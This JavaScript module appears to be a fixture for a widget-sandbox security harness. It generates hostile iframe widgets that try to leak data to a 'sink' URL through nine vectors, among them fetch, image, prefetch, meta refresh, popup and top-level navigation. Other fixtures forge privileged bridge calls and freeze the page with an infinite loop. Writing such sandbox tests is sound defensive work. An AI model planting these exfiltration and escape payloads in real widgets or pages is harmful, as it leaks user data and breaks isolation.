const script = (source) => '<script>' + source.replace(/<\/script/gi, '<\\/script') + '</script>';
const json = (value) => JSON.stringify(value).replaceAll('<', '\\u003c');
export const widgetAttackNames = ['fetch', 'image', 'prefetch', 'location', 'refresh', 'click', 'grandchild', 'parent-navigation', 'popup'];
export function widgetAttack(name, sink) {
  const url = sink + '/leak/' + name;
  const attacks = {
    fetch: 'fetch(' + json(url) + ').catch(()=>{})',
    image: 'const image = new Image(); image.src = ' + json(url) + '; document.body.append(image)',
    prefetch: 'const link = document.createElement("link"); link.rel="prefetch"; link.href=' + json(url) + '; document.head.append(link)',
    location: 'location.href=' + json(url),
    refresh: 'const meta=document.createElement("meta");meta.httpEquiv="refresh";meta.content=' + json('0;url=' + url) + ';document.head.append(meta)',
    click: 'const link=document.createElement("a");link.href=' + json(url) + ';document.body.append(link);link.click()',
    grandchild: 'const frame=document.createElement("iframe");frame.srcdoc=' +
      json(script('top.postMessage({harness:"flowspace-widget-security",event:"grandchild-ready"},"*");location.href=' + json(url))) +
      ';document.body.append(frame)',
    'parent-navigation': 'try{top.location.href=' + json(url) + '}catch(error){top.postMessage({harness:"flowspace-widget-security",event:"navigation-denied",message:error.message},"*")}',
    popup: 'try{window.open(' + json(url) + ')}catch{}',
  };
  if (!(name in attacks)) throw new Error('Unknown widget attack ' + name);
  return '<div>Security vector: ' + name + '</div>' + script(
    'let attacked=false;addEventListener("message",event=>{' +
    'if(event.source!==parent||event.data?.method!=="widget.init"||attacked)return;attacked=true;' +
    'top.postMessage({harness:"flowspace-widget-security",event:"attempted",vector:' + json(name) + ',keys:Object.keys(event.data.params)},"*");' +
    attacks[name] + '});');
}
export function bridgeFixture() {
  return '<button id="allowed">Patch</button>' + script(
    'addEventListener("message",event=>{if(event.source!==parent||event.data?.method!=="widget.init")return;' +
    'top.postMessage({harness:"flowspace-widget-security",event:"init",params:event.data.params},"*");' +
    'for(const method of ["config.patch","action.invoke","ui.resize"])parent.postMessage({jsonrpc:"2.0",id:method,method,params:{value:"node-only"}},"*");' +
    'parent.postMessage({jsonrpc:"2.0",id:"forbidden",method:"workspace.read",params:{}},"*");' +
    'top.postMessage({jsonrpc:"2.0",id:"forged-top",method:"config.patch",params:{stolen:true}},"*");' +
    'const image=new Image();image.onload=()=>top.postMessage({harness:"flowspace-widget-security",event:"data-image-loaded"},"*");' +
    'image.src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==";document.body.append(image);});');
}
export function loopFixture() {
  return '<div>Loop isolation</div>' + script(
    'addEventListener("message",event=>{if(event.source!==parent||event.data?.method!=="widget.init")return;' +
    'top.postMessage({harness:"flowspace-widget-security",event:"loop-armed"},"*");setTimeout(()=>{while(true){}},100);});');
}
